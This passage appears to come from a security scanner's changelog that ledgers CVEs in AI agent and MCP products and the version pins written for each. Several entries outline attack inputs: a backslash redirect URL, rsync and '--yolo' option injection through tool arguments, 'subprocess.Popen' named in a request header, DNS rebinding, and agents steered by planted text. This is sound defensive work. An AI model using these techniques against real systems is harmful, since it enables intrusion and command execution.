and calls `execFileSync` with an argument list. `latest` was 0.18.1 on both names, so a version
must be stated; from 0.18.0 the CLI is `run-local-ci`, which starts fixed. Not an MCP surface.
The record names no package coordinate, and OSV holds only a git range, so `aak update` adds
nothing for it.

### CVE-2026-144226 (not filed): new image pin 2026-12-04

**Kiro Crew gets `AAK-KIROCREW-CVE-2026-144226-001`: the image `ghcr.io/kirodotdev/kirocrew`
below 0.9.0, MEDIUM.** Amazon's agent orchestration layer for Kiro CLI created its data home's
session transcripts, memory and knowledge databases, logs and configuration readable by every
local user on macOS and Linux (CVSS 3.1 5.5, CWE-276, GHSA-5q82-hvvc-5gj3, AWS bulletin
2026-209-AWS). The advisory names no package, and says other host users reach the image's
files only through a host bind mount. 0.9.0's changelog states that data home files are created
readable by the owner alone.

Kiro Crew installs from a wheel on its own download site, desktop packages or the GHCR image,
tagged `X.Y.Z` from 0.1.1, after 0.1.0 nightly builds, with `-insider.N` and `-nightly.N`
builds of each release; `latest` and `stable` were the 0.14.1 digest. Only the image tag is a version a project states, so the rule reads it, and
its limitation says that a named volume, the README's, exposes nothing to other host users.
PyPI's `kirocrew` (1.0.0 and 1.0.1) is a placeholder with no code and no project link, so there
is no package row. The range is the vendor's. Not an MCP surface. The record names no package,
so `aak update` adds nothing for it.

### CVE-2026-144586 (not filed): new pin 2026-12-04

**LangBot gets `AAK-MCP-LANGBOT-CVE-2026-144586-001`: PyPI `langbot` from 4.10.0 through 4.11.9,
and the image `rockchin/langbot` at the same tags, HIGH, with no fixed release.** A stdio MCP
server run in LangBot's Box sandbox with a host path has that directory staged into the
sandbox's shared workspace under `.mcp/<process id>/workspace` by `os.unlink`, `shutil.rmtree`
and `shutil.copytree` on the host. Code in the sandbox can write that tree, so it swaps `.mcp`,
the process directory or `workspace` for a symlink, and the next staging or cleanup deletes or
overwrites what the link points to as the LangBot service (CVSS 3.1 8.2, CWE-59). VulnCheck's
record names `pkg:pypi/langbot` up to and including 4.11.9.

Read in the wheels: 4.9.6 and 4.9.7 have no `loaders/mcp_stdio.py`; 4.10.0b1, 4.10.0, 4.10.11,
4.11.0 and 4.11.9 stage the workspace. The fix, LangBot PR 3284 (22bff083, merged 30 Nov), takes
host mounts and the staging out of Box; it is 187 commits past v4.11.9 and in no release, and
4.11.9 was the newest on PyPI and `latest` on Docker Hub. So the floor is the next patch, 4.11.10,
as with MetaMCP and Agent Zero, and a reference with no version is reported. The project's
compose file runs `rockchin/langbot:latest`, so the image has a row for the same rule, with
`floating_affected`; the `-valkey`, `-milvus` and `-seekdb` builds read as their release.

`AAK-MCP-LANGBOT-CVE-2026-54449-001` stays: it reports every release, presence-only, for a
different flaw (any signed-in user configures a stdio command), with no fix to share, so this
record does not join it. After `aak update` the feed reports the record's range at HIGH and
stands down where the pin reports, so releases below 4.10.0, which stage nothing, are reported
there alone; measured. npm's `langbot` is a placeholder that points at another project's SDK, so
the row is PyPI's.

### CVE-2026-143808 (not filed): joins `AAK-AGENTZERO-CVE-2026-138389-001` 2026-12-04

**Agent Zero: the record joins the rule of 2026-12-02, HIGH, no range change.** VulDB's record
names Agent Zero by CPE and lists 2.0 to 2.16, as CVE-2026-138389 does, and puts the flaw in the
API authentication middleware (CVSS 3.1 7.3, CWE-306). The proof of concept it cites: with no
`AUTH_LOGIN` in `usr/.env`, `requires_auth` returns before any check, and the request chain that
follows ends in commands run in the container. Read at v2.16, main, `ready` and `v3`:
`requires_auth` lets the request through when `get_credentials_hash()` gives None, which main's
`helpers/login.py` does without `AUTH_LOGIN`, and no startup script at v2.16 sets the variable. CVE-2026-138389 is the same fail-open reached
by losing the line during a save. Same code, same releases, same band and no fix for either, so
the record joins the rule rather than getting a second one that reports every tag again. The
rule's title, description and remediation now cover a login never set, and say that PR 2079,
still unmerged, covers only a lost line. Measured: tags v2.0 to v2.16 and `latest` are reported
with both CVE ids in the evidence, v2.17 is not. The record names no package, so `aak update`
adds nothing for it.

### CVE-2026-143869 and CVE-2026-143870 (not filed): out of scope 2026-12-04

**OpenBMB Internet of Agents: out of scope, no rule and no row.** VulDB's records put a missing
authentication check on the `/chatlist_ws` WebSocket (CVE-2026-143869, CVSS 3.1 7.3, CWE-306)
and unhandled errors in the `/ws/{agent_name}` message loop (CVE-2026-143870, 5.3, CWE-755) in
`im_server/app.py`, both up to commit 9d78e88e, OpenBMB/IoA issues 24 and 25. The file is
unchanged since the initial commit of 8 Jul 2024, and 9d78e88e (4 Oct 2025) is main's head, so
there is no fix. The repository has no tag and no release. Its compose files build images and
tag them `ioa-server:latest`, a local name; the README also offers Docker Hub's
`weize/ioa-server`, whose one tag is `latest`, pushed on 2 Aug 2024. PyPI's `ioa` is a 2020
package of another project. Nothing a project declares states a version,
so there is nothing to pin. A tagged release, a package or an image tagged by version would
reopen it.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-144453 | 6.5 | `agentcrew-ai` (PyPI), `daltonnyx/agentcrew` (image) | **New pin** `AAK-MCP-AGENTCREW-CVE-2026-144453-001` (MEDIUM): 0.6.11 up to 0.25.0, read in the wheels, where jsonref arrives; fixed in 0.25.1. A stated version required. | not filed |
| CVE-2026-142652 | 7.7 | Agenta API (image `ghcr.io/agenta-ai/agenta-api`) | **New image pin** `AAK-AGENTA-CVE-2026-142652-001` (HIGH): v0.49.0 up to v0.122.4, read at the git tags; fixed in v0.122.5. PyPI's `agenta` is the SDK, with no API code. Not an MCP surface. | not filed |
| CVE-2026-77418 | 8.8 | `dtu-github-actions`, `@redwoodjs/agent-ci` (npm) | **New pin** `AAK-AGENTCI-CVE-2026-77418-001` (HIGH): 0.8.0 up to 0.16.2, read in the tarballs; 0.8.0, which the advisory leaves out, ships 0.8.1's code. Fixed in 0.17.0. Not an MCP surface. | not filed |
| CVE-2026-144226 | 5.5 | Kiro Crew (image `ghcr.io/kirodotdev/kirocrew`) | **New image pin** `AAK-KIROCREW-CVE-2026-144226-001` (MEDIUM): tags below 0.9.0, the vendor's range. The wheel and desktop installs state no version; PyPI's `kirocrew` is a placeholder. Not an MCP surface. | not filed |
| CVE-2026-144586 | 8.2 | `langbot` (PyPI), `rockchin/langbot` (image) | **New pin** `AAK-MCP-LANGBOT-CVE-2026-144586-001` (HIGH): 4.10.0 up to 4.11.9, read in the wheels; no fixed release, so `latest` and an unversioned reference are reported. Its own rule beside the CVE-2026-54449 row. | not filed |
| CVE-2026-143808 | 7.3 | Agent Zero (image `agent0ai/agent-zero`) | **Joins** `AAK-AGENTZERO-CVE-2026-138389-001` (HIGH), no range change: the same fail-open, reached when no login is ever set; every tag through v2.16. | not filed |
| CVE-2026-143869 | 7.3 | OpenBMB Internet of Agents (GitHub only) | **Out of scope**: the record names a commit, and the project publishes no tag, release, package or versioned image. | not filed |
| CVE-2026-143870 | 5.3 | OpenBMB Internet of Agents (GitHub only) | **Out of scope**, on the same basis as CVE-2026-143869. | not filed |

## 2026-12-04 (v0.6.37): #1283 to #1292, one new version pin, two new image pins, one record left to the advisory feed and two out of scope

The watcher filed these six on 26 Nov: #1283, #1284, #1285, #1289, #1291 and #1292. Each is read
here on 2026-12-04 against NVD's API record, its CVE record, the vendor's advisory or ZDI's, and
what ships: the AutoGPT Platform's source at its git tags and its Docker Hub tags, LiteLLM's
wheels, Electerm's npm tarballs, and wordpress.org's plugin pages. NVD's records are saved
unedited under tests/fixtures/nvd_cna. Each claim is measured with the scanner on a firing
fixture and a negative one (tests/test_cve_batch_2026_12_04_records.py).

### CVE-2026-133462 (#1283): new image pin 2026-12-04

**The AutoGPT Platform gets `AAK-MCP-AUTOGPT-CVE-2026-133462-001`: the Docker Hub image
`significantgravitas/autogpt` from 0.7.1 below 0.11.1, HIGH.** GHSA-rjgp-whm3-w5mj:
`MCPToolBlock`, reached with no credential selected, looked one up among the runner's own stored
MCP credentials by the node's server URL, a value the agent's author saved, and the executor
dropped any credential the runner picked for the run. So a shared or marketplace agent called any
tool on the runner's MCP server account and could send the result anywhere (CVSS 3.1 8.7,
CWE-441 and CWE-863). The record gives the platform 0.6.49 below 0.11.0 and the image 0.7.1 below
0.11.1. It is the platform's own MCP client block, so the rule carries MCP ids.

Read in the source at the platform tags: `blocks/mcp/block.py` is absent at v0.6.48 and has
`_auto_lookup_credential` at v0.6.49, v0.7.1 and v0.10.0; v0.11.0 carries the fix (a10e5b23) and
has no lookup. As on 2026-11-26 (`AAK-AUTOGPT-CVE-2026-130178-001`), the image is what a
deployment names. Docker Hub has v0.7.1 to v0.10.0, then v0.11.1, with no v0.11.0, each beside a
`sha-` tag naming its platform tag's commit, and `latest` was the v0.12.2 digest. So the row takes
the advisory's image range. `significantgravitas/auto-gpt` and PyPI's `agpt` are AutoGPT Classic,
PyPI's and npm's `autogpt` are other projects, and the platform's git tags
(`autogpt-platform-beta-v0.11.0`) are not the `vX.Y.Z` form a repository pin reads. The record
names no package, so `aak update` adds nothing for it.

### CVE-2026-133449 (#1289): new image pin 2026-12-04

**The AutoGPT Platform gets `AAK-AUTOGPT-CVE-2026-133449-001`: the same image from 0.7.1 below
0.11.1, MEDIUM.** GHSA-hp9v-vh5x-5jv3: the outbound HTTP helper decided whether a redirect left
the origin by parsing its target with `urlparse`, while the next hop parsed it with `parse_url`,
which turns a backslash into a slash. A `Location` of `http://host-a\@host-b/` therefore passed as
same-origin and the request went to host-a with its credentials (CVSS 3.1 5.3, CWE-436). The
record gives the platform 0.6.1 below 0.11.0 and the image 0.7.1 below 0.11.1.

Read at the tags: v0.7.1 and v0.10.0 compare the `urlparse` result; v0.11.0 (ef7f41ce) parses the
target once and hands that parse to the hop. One release fixes both AutoGPT records, but this is
a different flaw in a lower band, so it gets its own rule. The helper carries every block's
requests, the MCP client's among them, which is how 2026-11-26 read CVE-2026-130178 in the same
file, so this rule carries no MCP id.

### CVE-2026-136535 (#1285): new pin 2026-12-04

**LiteLLM gets `AAK-MCP-LITELLM-CVE-2026-136535-001`: PyPI `litellm` from 1.74.3 below 1.104.0,
HIGH, with no fixed release.** ZDI-26-1031 (18 Nov, updated 24 Nov): the string a proxy admin
saves as a stdio MCP server's command reaches a system call unvalidated, so the admin runs code as
the proxy's service account (CVSS 3.0 7.2, CWE-78). ZDI published it as a 0-day. Its timeline says
LiteLLM closed the report as a false positive, reopened it, then said on 17 Nov that no separate
patch is coming and disputed that the report describes a vulnerability. The mitigation the vendor
gave: from 1.104.0, stdio servers are off unless `LITELLM_ENABLE_MCP_STDIO=true` is set in the
environment. ZDI's record names 1.88.0 alone and leaves every other release unknown.

Read in the wheels: 1.74.2 has no stdio transport; 1.74.3 adds it, running the command and
arguments saved with the server; 1.83.6 and 1.88.0 check the command against an allowlist (`npx`,
`uvx`, `python`, `python3`, `node`, `docker`, `deno`) whose own comment says `python -c` still runs
code; 1.102.4, 1.103.2 and 1.103.11 have no gate; 1.104.0 adds `stdio_gate.py`, and 1.112.1,
`latest`, keeps it. So the row runs from 1.74.3 to the mitigation release. That floor is the one
the vendor named, not a fix: a proxy on 1.104.0 or later started with the variable set runs admin
commands again and is not reported, which the rule says. The older lines' patch releases cut
after 1.104.0 (1.103.3 to 1.103.11 and the rest) sort below it and are reported.

No existing rule covers it. `AAK-LITELLM-CVE-2026-30623-PIN-001` reports the earlier stdio command
flaw below 1.83.7, and 1.88.0 passes it. The rows of CVE-2026-59822, CVE-2026-114612 and
CVE-2026-40217 stay. The record names no package, so `AAK-KNOWN-VULN-001` does not report it, and
npm's `litellm` is another project.

### CVE-2026-136630 (#1284): no pin, advisory feed 2026-12-04

**Electerm gets no pin; `AAK-KNOWN-VULN-001` reports npm `electerm` below 5.9.0 after `aak
update`.** VulnCheck's record: the MCP Server widget listened on 127.0.0.1:30837 with no API key
by default and checked neither the Host nor the Origin header, so a web page that rebinds its name
to 127.0.0.1 called its tools and ran commands on the machine and in open SSH sessions (CVSS 3.1
7.5, CWE-346). GHSA-45rj-2wq9-r9mr gives up to 5.8.1, fixed by 572551df on 2 Nov; the record gives
below 5.9.0 and names `pkg:npm/electerm`. The widget arrived on 1 Jan 2026 (18b73ce0).

Electerm is a desktop terminal app shipped as GitHub release builds. npm's `electerm` comes from
the same maintainer (electerm/electerm-npm), published beside each release, and it is an
installer. Read in the 5.8.0 and 5.9.0 tarballs: its postinstall asks electerm.org for the current
version and downloads that release, whatever the package's own version, and electerm.org named
v6.0.6 on 2026-12-04. So `electerm@5.8.0` installed today runs 6.0.6, and a pin on the installer's
version would judge when it was published, not which app runs. There is no pin.

The record's packageURL maps it to npm all the same: after `aak update`, `AAK-KNOWN-VULN-001`
reports a package.json or lockfile naming `electerm` below 5.9.0 and passes 5.9.0, measured. That
reads the installer's version, with the same limit. npm has no 5.8.1 (5.8.0, then 5.9.0).
electerm-web, a separate repository that ships the image `zxdong262/electerm-web` with its own
copy of the widget, is named by neither the record nor the advisory and gets no row. An advisory
naming it would make that image a pin.

### CVE-2026-131589 and CVE-2026-131688 (#1291, #1292): out of scope

**AI Engine (CVE-2026-131589, #1291), as #1186 and #1115 were.** Wordfence: the
`/mwai/v1/helpers/create_image` route saved a fetched file under the extension its URL named when
the request gave no file name, so an Editor placed HTML, SVG or script in the uploads folder, up
to and including 3.9.4. The changeset Wordfence cites runs from 3.9.4 to 3.9.5. It is the
wordpress.org plugin `ai-engine` again, 3.9.9 on 2026-12-04. npm has no `ai-engine`, PyPI's is
an unrelated 0.0.1 of 2020, and AAK reads no composer manifest, so a wpackagist requirement is not
read either.

**Secure MCP Server (CVE-2026-131688, #1292).** Wordfence: any valid MCP bearer token, a
scope-limited connection-test token included, was accepted on any WordPress endpoint such as
admin-ajax.php, and its holder got the token owner's Administrator role, up to and including
1.5.8. It is the wordpress.org plugin `miniorange-secure-mcp-server`, 1.5.11 on 2026-12-04. npm
and PyPI have no package under that name or `secure-mcp-server`, and no file AAK reads states its
version, the basis of the WordPress-plugin rows since #490.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-133462 | 8.7 | AutoGPT Platform (image `significantgravitas/autogpt`) | **New image pin** `AAK-MCP-AUTOGPT-CVE-2026-133462-001` (HIGH): from 0.7.1 up to 0.11.1, the advisory's image range; the platform fix is v0.11.0, which has no image. | #1283 |
| CVE-2026-136630 | 7.5 | Electerm (npm `electerm`, an installer) | No new rule, no pin. Reported by `AAK-KNOWN-VULN-001` after `aak update`: npm `electerm` below 5.9.0, measured. The installer downloads the current release whatever its own version. | #1284 |
| CVE-2026-136535 | 7.2 (3.0) | `litellm` (PyPI) | **New pin** `AAK-MCP-LITELLM-CVE-2026-136535-001` (HIGH): 1.74.3 up to 1.104.0, read in the wheels. ZDI's 0-day, no fixed release named; 1.104.0 is the vendor's mitigation, stdio off unless `LITELLM_ENABLE_MCP_STDIO=true`. A stated version required. | #1285 |
| CVE-2026-133449 | 5.3 | AutoGPT Platform (image `significantgravitas/autogpt`) | **New image pin** `AAK-AUTOGPT-CVE-2026-133449-001` (MEDIUM): from 0.7.1 up to 0.11.1, the advisory's image range. Not an MCP surface. | #1289 |
| CVE-2026-131589 | 7.2 | AI Engine (wordpress.org plugin `ai-engine`) | **Out of scope**, non-pinnable: no artifact AAK reads. Affected up to and including 3.9.4; the changeset NVD cites runs to 3.9.5. | #1291 |
| CVE-2026-131688 | 8.1 | Secure MCP Server (wordpress.org plugin `miniorange-secure-mcp-server`) | **Out of scope**, non-pinnable: no artifact AAK reads. Affected up to and including 1.5.8. | #1292 |

CVSS is NVD's CVSS 3.1 score where it has one, and ZDI's CVSS 3.0 score for CVE-2026-136535,
which has no other.

## 2026-12-04 (v0.6.37): #1287, #1295 to #1299, three n8n records in the advisory feed, 3 new rules

Six records the watcher filed from 26 to 28 Nov, each on a product the pin tables already name,
read against NVD's API record and the CVE record as saved on 2026-12-04
(tests/fixtures/nvd_cna), the vendors' GitHub advisories, and the wheels, the npm tarballs and
n8n's release commits. Three get new pins, one rule per record: Pydantic AI Harness's browser
egress gaps, Bagel's rsync option injection and PDF Reader MCP's DNS rebinding window. The three
VulnCheck records for n8n are general n8n flaws, not on its MCP surface, so as on 2026-11-14 they
stay in the advisory feed and no n8n floor moves. Where a range below differs from the record's,
the section says why. Each claim is measured with the scanner in
tests/test_cve_batch_2026_12_04_pins.py.

### CVE-2026-136641 (#1287): new pin 2026-12-04

**Pydantic AI Harness gets `AAK-PYDANTICAI-HARNESS-CVE-2026-136641-001`: PyPI
`pydantic-ai-harness` from 0.24.0 below 0.74.0, LOW.** `PlaywrightBrowser` applies its egress
policy to the requests and the WebSockets a page opens, but WebRTC and WebTransport
connections, WebSockets opened with `WebSocketStream` and the requests Chromium itself sends for
FedCM never reach it, so script on a page the agent opens sends traffic to hosts and ports the
policy refuses, and reads what a WebSocketStream server on a private address answers (CWE-918).
The record (Pydantic's CNA) and GHSA-mj96-6529-3cpf give 0.24.0 through 0.73.0, fixed in 0.74.0.
Read in the wheels: 0.23.0 has no `playwright` capability; 0.24.0 and 0.73.0 send page requests
through a route guard and WebSockets through a guard of their own, and leave those APIs alone;
0.74.0 deletes `RTCPeerConnection`, `webkitRTCPeerConnection`, `WebTransport`,
`WebSocketStream`, `IdentityCredential` and `IdentityProvider` from every page and frame and
starts Chromium with `--disable-blink-features=FedCm,WebSocketStream`. `latest` was 0.78.0, so a
version must be stated. Not on npm, and not an MCP surface.

#1287 gives CVSS 6.8, MEDIUM: that was the vector the CNA published on 25 Nov (S:C/C:H), and
NVD's change history shows the CNA replaced it on 26 Nov with 3.7 (S:U/C:L), which the record and
the advisory carry now, so the rule is LOW. The watcher titled it against
`AAK-PYDANTICAI-HARNESS-CVE-2026-133161-001` (below 0.70.0) because it ran before the
CVE-2026-136638 row of 2026-11-29 existed. That row has the same component, range and fix, but
CVE-2026-136638 is a parsing flaw, a backslash that makes a URL hostless, rated MEDIUM, and this
one is a set of protocols the guard never sees, so it gets its own rule rather than joining.
0.24.0 to 0.73.0 fire both, and 0.24.0 to 0.69.0 the ANSI rule as well. The CNA record names the
package by collectionURL, so after `aak update` `AAK-KNOWN-VULN-001` reports it too, at MEDIUM,
the feed's lowest level, on the line the LOW pin reports, since the feed stands down only for a
finding at its own level or above; measured.

### CVE-2026-138028 (#1298): new pin 2026-12-04

**Bagel gets `AAK-MCP-BAGEL-CVE-2026-138028-001`: PyPI `bagel-mcp` below 2.5.5, HIGH.** The
pipeline config the `run_pipeline` tool takes can hold an rsync task, whose options were refused
only when a string contained `--quiet` or `--log-format`, so `-e`, `--rsh` or `--rsync-path` went
to `rsync` and ran a command as the server, which a model steered by planted text could ask for
(CWE-88, CVSS 3.1 7.5). VulnCheck's record names `pkg:pypi/bagel-mcp` below 2.5.5;
GHSA-gx2g-3pch-43q5 covers this flaw and the SQL flaw ledgered on 2026-11-28 together, fixed in
2.5.5 (Bagel PR 311). Read in the wheels: 2.5.1, the first release on PyPI, and 2.5.4 hold the
denylist in `pipeline/tasks/rsync_files.py`; 2.5.5 and 2.5.6 take options from an allowlist and
refuse a source that starts with `-`. `AAK-MCP-BAGEL-CVE-2026-138027-001` has the same range, but
it reports the SQL flaw, so this record gets its own rule, and every affected release fires both.
`latest` was 2.5.6, so a version must be stated. After `aak update` the feed reports the record
too and stands down where the pin reports it, measured.

### CVE-2026-138030 (#1299): new pin 2026-12-04

**PDF Reader MCP gets `AAK-MCP-PDFREADER-CVE-2026-138030-001`: npm `@sylphx/pdf-reader-mcp` from
2.4.1 below 3.0.15, 3.0.16, and 3.1.2 to 3.1.4, the record's releases, LOW.** The TypeScript URL
loader resolves a host and refuses private, loopback and metadata addresses (`validateUrlHop`),
then gives `fetch` the name, which resolves it again, so a DNS answer that changes between the two
reaches internal services and cloud metadata (CWE-367, CVSS 3.1 3.4). VulnCheck's record lists
2.4.1 through 3.0.14, 3.0.16, and 3.1.2 through 3.1.4; the vendor's GHSA-5r2f-7788-qp8v and
GHSA-rgg9-pwc3-jg39 name only 3.1.2 to 3.1.4, fixed in 3.2.0.

Which releases run that loader depends on the package's entry point, read in 24 of the tarballs
from 2.2.0 to 8.5.19 and in the registry's entry point for every release. 2.4.0 checks no address,
and 2.4.1 adds the check (the fix of GHSA-34gp-w56h-r2mv, an earlier advisory). 2.4.1 to 3.0.14 run
`dist/index.js`. 3.0.15's launcher runs only the native Rust server and fails closed. 3.0.16 runs
`dist/index.js` again. 3.0.17 and 3.0.18 start the Rust server in its default full-parity mode,
which sends `read_pdf` to the TypeScript handlers in `dist/legacy-engine-runtime.js`, the same
`fetchUrlBody`, and fall back to `dist/index.js` when the binary is missing. 3.1.0 and 3.1.1 ship
no TypeScript. 3.1.2 to 3.1.4 run `dist/index.js`. 3.2.0 to 3.2.2 start the native binary from a
platform package and import `dist/index.js` only when none is found or the TypeScript engine is
forced. 4.0.0 and later ship no TypeScript loader, and 7.0.0 and later are an alias of
`@sylphx/anymd`. The row takes the record's releases, as elsewhere, and the code finding that
disagrees goes in the limitation: 3.0.17 and 3.0.18, whose default mode reaches the same
`fetchUrlBody` by the launcher and the native binary's strings (read, not run), are not reported,
and neither are 3.2.0 to 3.2.2, which reach it only as a fallback. `latest` was 8.5.19, so a
version must be stated. The 2026-11-11 rule for CVE-2026-62264 (2.2.0 below 3.0.1) stays, and 2.4.1
to 3.0.0 fire both. The packageURL maps the record to npm, so after `aak update` the feed reports
the record's releases at MEDIUM beside the LOW pin, measured. PyPI's `pdf-reader-mcp` is zixma13's,
another project.

### CVE-2026-137957 (#1295), CVE-2026-137958 (#1296) and CVE-2026-137959 (#1297): left to the advisory feed

**No pin moves: `AAK-KNOWN-VULN-001` reports all three after `aak update`.** VulnCheck published
them on 27 Nov from n8n's advisories of 13 Nov, and the watcher titled each `pin floor stale`
against `AAK-MCP-N8N-CVE-2026-72768-001`, whose floor is 2.41.4, because their ranges run past
it. That rule reports flaws on n8n's MCP surface, and these are not:

- CVE-2026-137957 (#1295, CVSS 3.1 8.2, CWE-73, GHSA-c772-hjfp-gfc2): integration nodes built
  API request paths from unencoded record, table or resource IDs, so a webhook body with relative
  segments reached other endpoints with the node's stored credential. Below 1.123.96, 2.0.0 below
  2.47.6, 2.48.0 below 2.48.3, and 3.0.0 below 3.2.2.
- CVE-2026-137958 (#1296, 6.4, CWE-918, GHSA-g333-hr44-g82p): the AWS Bedrock Chat Model and
  Embeddings AWS Bedrock nodes sent requests to a custom runtime endpoint set in an AWS
  credential without n8n's SSRF protection, so a member who can create AWS credentials reaches
  internal addresses. Below 2.47.6, 2.48.0 below 2.48.3, and 3.0.0 below 3.2.2; no 1.x fix is
  named.
- CVE-2026-137959 (#1297, 8.2, CWE-862, GHSA-h59h-rf6m-7jp5): activating a workflow did not
  check that the user may use the credentials on its trigger nodes, so a member who knows another
  user's credential id registers webhooks with it. The ranges of CVE-2026-137957.

The fixes are in the security bundle commit each fixed release carries, read in GitHub's compare
of the release against the one before it: n8n@2.47.6 and n8n@2.48.3 add the
`require-encoded-path-segments` lint rule with the node changes, pass an egress filter to
`createBedrockRuntimeClient`, and add `checkTriggerCredentialAccess` to
`active-workflow-manager.ts`; n8n@1.123.96 adds the lint rule and the credential check and no
Bedrock change, as the record names no 1.x fix for it. Lower bounds are the records'. The Bedrock
nodes are model nodes an AI Agent uses, but the endpoint comes from a credential a member writes,
not from a tool call; an integration node can be an agent's tool, but the advisory names webhook
input, which is how the CVE-2026-126381 OracleDB vector store record went to the feed on
2026-11-14. Raising the HIGH rule's floor past 2.41.4 would report later releases under its own
CVEs, which they do not have, so it stays, as on 2026-11-07, 2026-11-11 and 2026-11-14.

VulnCheck's records name `pkg:npm/n8n`, so `aak update` maps all three with no map row. Measured
on a feed holding each record as `nvd_feed` converts it: 1.123.95, 2.0.0, 2.45.5, 2.47.5, 2.48.0
and 2.48.2 report CVE-2026-137957 and CVE-2026-137959 at HIGH; CVE-2026-137958, at MEDIUM,
reports those 2.x releases and the 1.x line, 1.123.96 to 1.123.103 included; 2.47.6, 2.47.7,
2.48.3, 2.49.9 and 2.50.6 (`latest`) report none. At 2.47.5 and 2.48.2 no n8n pin fires, so the
feed reports the three alone. None is in the bundled feed, so without `aak update` none is
reported, and the `n8nio/n8n` image is not read. The watcher still finds 2.45.5 and later
unreported by any pin, and this section names the three, so it does not file them again.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-136641 | 3.7 | `pydantic-ai-harness` (PyPI) | **New pin** `AAK-PYDANTICAI-HARNESS-CVE-2026-136641-001` (LOW): 0.24.0 up to 0.73.0, read in the wheels; fixed in 0.74.0. Its own rule beside the CVE-2026-136638 row; the issue's 6.8 was the CNA's first score. A stated version required. Not an MCP surface. | #1287 |
| CVE-2026-137957 | 8.2 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.123.96, 2.0.0 below 2.47.6, 2.48.0 below 2.48.3 and 3.0.0 below 3.2.2, at HIGH. Integration nodes. No pin. | #1295 |
| CVE-2026-137958 | 6.4 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 2.47.6, 2.48.0 below 2.48.3 and 3.0.0 below 3.2.2, at MEDIUM, the 1.x line included. AWS Bedrock nodes. No pin. | #1296 |
| CVE-2026-137959 | 8.2 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.123.96, 2.0.0 below 2.47.6, 2.48.0 below 2.48.3 and 3.0.0 below 3.2.2, at HIGH. Workflow activation. No pin. | #1297 |
| CVE-2026-138028 | 7.5 | `bagel-mcp` (PyPI) | **New pin** `AAK-MCP-BAGEL-CVE-2026-138028-001` (HIGH): every release below 2.5.5, read in the wheels. Its own rule beside the CVE-2026-138027 row. A stated version required. | #1298 |
| CVE-2026-138030 | 3.4 | `@sylphx/pdf-reader-mcp` (npm) | **New pin** `AAK-MCP-PDFREADER-CVE-2026-138030-001` (LOW): 2.4.1 up to 3.0.14, 3.0.16 and 3.1.2 to 3.1.4, the record's releases; the limitation states that 3.0.17 and 3.0.18 reach the same loader by default, read in the tarballs. A stated version required. | #1299 |

## 2026-12-03 (v0.6.37): agent and MCP records of 2 and 3 Dec and Docker MCP Gateway's eight records, 13 new rules

Twenty-one records, read against NVD's API record and the CVE record as saved on 2026-12-03
(tests/fixtures/nvd_cna), and against the npm tarballs, the wheels, the release tags and the
image tags: twelve published on 2 and 3 Dec, the eight records of Docker's MCP Gateway (six of
2 Dec, CVE-2026-55887 of September and CVE-2025-64443 of December 2025, never ledgered here),
and claw-code's CVE-2026-128115, asked about again. The watcher filed none. Eleven new PyPI and
npm pins and one image pin carry the twelve, one rule per record, and DBHub's rule has an image
row as well. The eight Docker records go to `AAK-MCP-GATEWAY-DEPLOY-001`, a rule written beside
this batch for the `docker/mcp-gateway` image and `docker mcp gateway run`. claw-code still
publishes nothing a project can declare or launch, so it gets no row. Four rules have no floor,
since no release is fixed (gemini-mcp-tool, DBHub and the two MCP Documentation Server rules),
and n8n's stops where VulDB's list stops, although 2.50.6 has the same handler. Where a range
below differs from the record's, the section says why. Each claim is measured on a firing
fixture and a negative one, in tests/test_cve_batch_2026_12_03.py.

### CVE-2026-142487 (not filed): new image pin 2026-12-03

**joinly gets `AAK-MCP-JOINLY-CVE-2026-142487-001`: the image `ghcr.io/joinly-ai/joinly` from
v0.3.2 below v0.5.4, CRITICAL.** joinly's MCP server takes per-session settings from a
`joinly-settings` request header, and its component fields accept a dotted `module.Class`
path, which `_resolve` in container.py imports and the container builds with the header's
`*_args`, so a client with no credential names `subprocess.Popen` and runs a command in the
container (CWE-470, CVSS 3.1 9.8). VulnCheck's record gives 0.3.2 below 0.5.4 and names the
project by `pkg:github`.

Read at the tags: v0.3.1's `_resolve` already takes a dotted path, but its server reads no
header; v0.3.2 adds `_extract_settings()`; v0.5.3 is the same; v0.5.4 (joinly PR 183, merged
as 0e420f5c) refuses a dotted path. The order asked for a PyPI pin on `joinly`, and there is
none to make: PyPI's `joinly` is richwhitjr's 0.1.1 of 2024, another project, `joinly-client`
is joinly's client and runs no server, and npm has neither. The server ships as
`ghcr.io/joinly-ai/joinly`, which the README runs and which listens on 0.0.0.0, tagged by
release from v0.1.0, with `-cuda` and `-lite` builds from v0.3.3 that read as their release.
`latest`, `latest-cuda` and `latest-lite` were the v0.5.4 digests on 2026-12-03, so they are not
reported. So the rule is an image pin. The record maps to no package, so `aak update` adds
nothing for it.

### CVE-2026-142216 (not filed): new pin 2026-12-03

**gemini-mcp-tool gets `AAK-MCP-GEMINIMCPTOOL-CVE-2026-142216-001`: npm `gemini-mcp-tool` from
1.0.3, every release, HIGH.** `ask-gemini` and `brainstorm` pass the caller's `model` argument
to the Gemini CLI as the value after `-m`, unchecked, so the value can be an option of its own:
VulnCheck's advisory passes `--yolo`, the CLI's auto-approval switch, which an agent steered by
text it reads can choose (CWE-88, CVSS 3.1 7.5). The record gives every release through 1.1.8.

Read in the npm tarballs: 1.0.0 to 1.0.2 run `gemini -p` with no model argument; 1.0.3 adds
`model` and `-m`; 1.1.8, the newest and `latest`, still passes it as given, and so does main,
last changed on 18 Jun. No release is fixed, so the row is presence-only from 1.0.3, and an
unversioned reference, an `npx gemini-mcp-tool` launch included, is reported. The record's
packageURL maps it to npm, so after `aak update` `AAK-KNOWN-VULN-001` reports 1.0.0 to 1.0.2 and
stands down where the pin reports the same line, measured. PyPI has no `gemini-mcp-tool`.

### CVE-2026-142134 (not filed): new pin 2026-12-03

**AWS HealthOmics MCP Server gets `AAK-MCP-HEALTHOMICS-CVE-2026-142134-001`: PyPI
`awslabs.aws-healthomics-mcp-server` from 0.0.9 below 0.1.10, HIGH.** The workflow linting
tools write a caller's bundle into a temporary directory and run `python -m WDL check` with that
directory as the working directory, which `python -m` searches first, so a bundle file named
